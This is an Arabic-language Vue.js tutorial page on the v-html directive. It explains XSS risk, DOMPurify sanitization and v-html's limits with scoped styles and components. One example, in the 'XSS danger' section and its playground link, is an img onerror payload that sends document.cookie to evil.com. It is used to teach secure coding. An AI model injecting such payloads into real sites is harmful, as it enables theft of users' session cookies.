---
order: 15
title: 'كيف تحقن HTML خام في Vue ولماذا هو خطير؟'
difficulty: 'beginner'
tags: ['directives', 'security']
summary: 'v-html يعرض HTML خام عبر innerHTML. لا تستخدمه أبداً مع إدخال المستخدم لأنه يُمكّن هجمات XSS. استخدمه فقط مع محتوى موثوق ومُعقم.'
---

توجيه `v-html` يعرض سلسلة نصية كـ HTML خام بدلاً من نص عادي. يتجاوز تجميع قوالب Vue ويدرج HTML مباشرة في DOM باستخدام `innerHTML`. هذا مفيد لعرض محتوى غني موثوق (مخرجات markdown، محتوى CMS من نظامك الخاص)، لكنه يفتح الباب أمام هجمات Cross-Site Scripting (XSS) إذا كان المحتوى من إدخال المستخدم.

## الاستخدام الأساسي

```vue
<script setup>
const richContent = ref('<p>Hello <strong>world</strong></p>')
</script>

<template>
  <!-- Renders as styled HTML -->
  <div v-html="richContent" />

  <!-- Compare with text interpolation -->
  <div>{{ richContent }}</div>
  <!-- Shows: <p>Hello <strong>world</strong></p> as plain text -->
</template>
```

<PlaygroundLink code="<script setup>
const richContent = ref('<p>Hello <strong>world</strong></p>')
</script>
&#10;<template>
&#10;  <div v-html=&quot;richContent&quot; />
&#10;  <div>{{ richContent }}</div>
&#10;</template>" />

الأقواس المزدوجة المتعرجة `{{ }}` تهرب كيانات HTML تلقائياً. `v-html` لا يفعل.

## خطر XSS

```vue
<script setup>
// Imagine this comes from a comment form, URL parameter, or database
const userComment = ref(
  'Nice post! <img src="x" onerror="document.location=\'https://evil.com/steal?cookie=\'+document.cookie">'
)
</script>

<template>
  <!-- This executes the attacker's JavaScript -->
  <div v-html="userComment" />
</template>
```

<PlaygroundLink code="<script setup>
// Imagine this comes from a comment form, URL parameter, or database
const userComment = ref(
  'Nice post! <img src=&quot;x&quot; onerror=&quot;document.location=\'https://evil.com/steal?cookie=\'+document.cookie&quot;>'
)
</script>
&#10;<template>
&#10;  <div v-html=&quot;userComment&quot; />
</template>" />

معالج `onerror` يعمل بمجرد أن يحاول المتصفح تحميل الصورة المعطوبة. المهاجم لديه الآن ملفات تعريف الارتباط الخاصة بالمستخدم. نواقل هجوم أخرى تشمل وسوم `<script>` (رغم أن `innerHTML` لا ينفذها)، `<iframe>`، `<svg onload>`، ومعالجات الأحداث على أي عنصر.

## متى يكون v-html آمناً

المحتوى يجب أن يأتي من مصدر تتحكم فيه بالكامل:

```vue
<script setup>
import { marked } from 'marked'

// Content written by YOUR team, stored in YOUR CMS
const markdownSource = '## Title\n\nSome **bold** text'
const rendered = computed(() => marked(markdownSource))
</script>

<template>
  <article v-html="rendered" />
</template>
```

<PlaygroundLink code="<script setup>
import { marked } from 'marked'
&#10;// Content written by YOUR team, stored in YOUR CMS
const markdownSource = '## Title\n\nSome **bold** text'
const rendered = computed(() => marked(markdownSource))
</script>
&#10;<template>
  <article v-html=&quot;rendered&quot; />
</template>" />

حتى مع المحتوى الموثوق، قم بتعقيم الكود كطبقة دفاع إضافية.

## تعقيم HTML

إذا كان يجب عليك عرض HTML من المستخدم، قم بتعقيمه أولاً باستخدام مكتبة مثل DOMPurify:

```bash
npm install dompurify
```

```vue
<script setup>
import DOMPurify from 'dompurify'

const userContent = ref('<p>Hello</p><script>alert("xss")<\/script>')

const safeHtml = computed(() => DOMPurify.sanitize(userContent.value))
</script>

<template>
  <!-- Script tag is stripped, only <p>Hello</p> remains -->
  <div v-html="safeHtml" />
</template>
```

<PlaygroundLink code="<script setup>
import DOMPurify from 'dompurify'
&#10;const userContent = ref('<p>Hello</p><script>alert(&quot;xss&quot;)<\/script>')
&#10;const safeHtml = computed(() => DOMPurify.sanitize(userContent.value))
</script>
&#10;<template>
&#10;  <div v-html=&quot;safeHtml&quot; />
</template>" />

DOMPurify يزيل الوسوم والسمات الخطرة مع الاحتفاظ بعناصر التنسيق الآمنة مثل `<p>` و `<strong>` و `<em>` و `<a>` (مع `href` مُعقم) و `<img>` (بدون معالجات أحداث).

## قيود v-html

Vue لا يعالج HTML المحقون:

```vue
<script setup>
const html = ref('<my-component>Hello</my-component>')
</script>

<template>
  <!-- my-component will NOT be mounted as a Vue component -->
  <div v-html="html" />
</template>
```

<PlaygroundLink code="<script setup>
const html = ref('<my-component>Hello</my-component>')
</script>
&#10;<template>
&#10;  <div v-html=&quot;html&quot; />
</template>" />

المحتوى المحقون بـ `v-html` هو DOM خام. مكونات Vue، التوجيهات (`v-if`، `v-for`)، وتركيب القالب (`{{ }}`) داخله تُتجاهل. إذا كنت بحاجة إلى قوالب ديناميكية، استخدم دوال العرض أو مُجمّع وقت التشغيل.

## الأنماط النطاقية لا تُطبق

```vue
<style scoped>
p {
  color: red;
}
</style>

<template>
  <!-- The <p> inside v-html won't be red -->
  <div v-html="'<p>Not styled</p>'" />
</template>
```

<PlaygroundLink code="<style scoped>
p {
  color: red;
}
</style>
&#10;<template>
&#10;  <div v-html=&quot;'<p>Not styled</p>'&quot; />
</template>" />

الأنماط النطاقية تضيف سمة `data-v-xxxxx` للعناصر التي يجمعها Vue. العناصر المحقونة بـ `v-html` لا تحصل على تلك السمة، لذا المحددات النطاقية لا تتطابق. استخدم `:deep()` لاستهدافها:

```vue
<style scoped>
div :deep(p) {
  color: red;
}
</style>
```

<PlaygroundLink code="<style scoped>
div :deep(p) {
  color: red;
}
</style>" />

## بدائل v-html

| الاحتياج | النهج |
| ------------------------ | -------------------------------------- |
| عرض نص مستخدم بأمان | `{{ text }}` (مُهرب تلقائياً) |
| عرض markdown | ترجمة إلى HTML + DOMPurify + `v-html` |
| نص غني من CMS الخاص بك | `v-html` (مصدر موثوق) |
| نص غني من المستخدم | DOMPurify + `v-html` |
| قوالب Vue ديناميكية | دوال العرض أو مُجمّع وقت التشغيل |

انظر أيضاً: [ما هي معدّلات الأحداث؟](/ar/q/event-modifier-order) · [كيف تنفذ معالجة الأخطاء الشاملة؟](/ar/q/global-error-handling) · [ما هو Virtual DOM؟](/ar/q/virtual-dom)

## المراجع

- [v-html](https://vuejs.org/api/built-in-directives.html#v-html) - توثيق Vue.js
- [Security](https://vuejs.org/guide/best-practices/security.html) - توثيق Vue.js
- [DOMPurify](https://github.com/cure53/DOMPurify) - GitHub
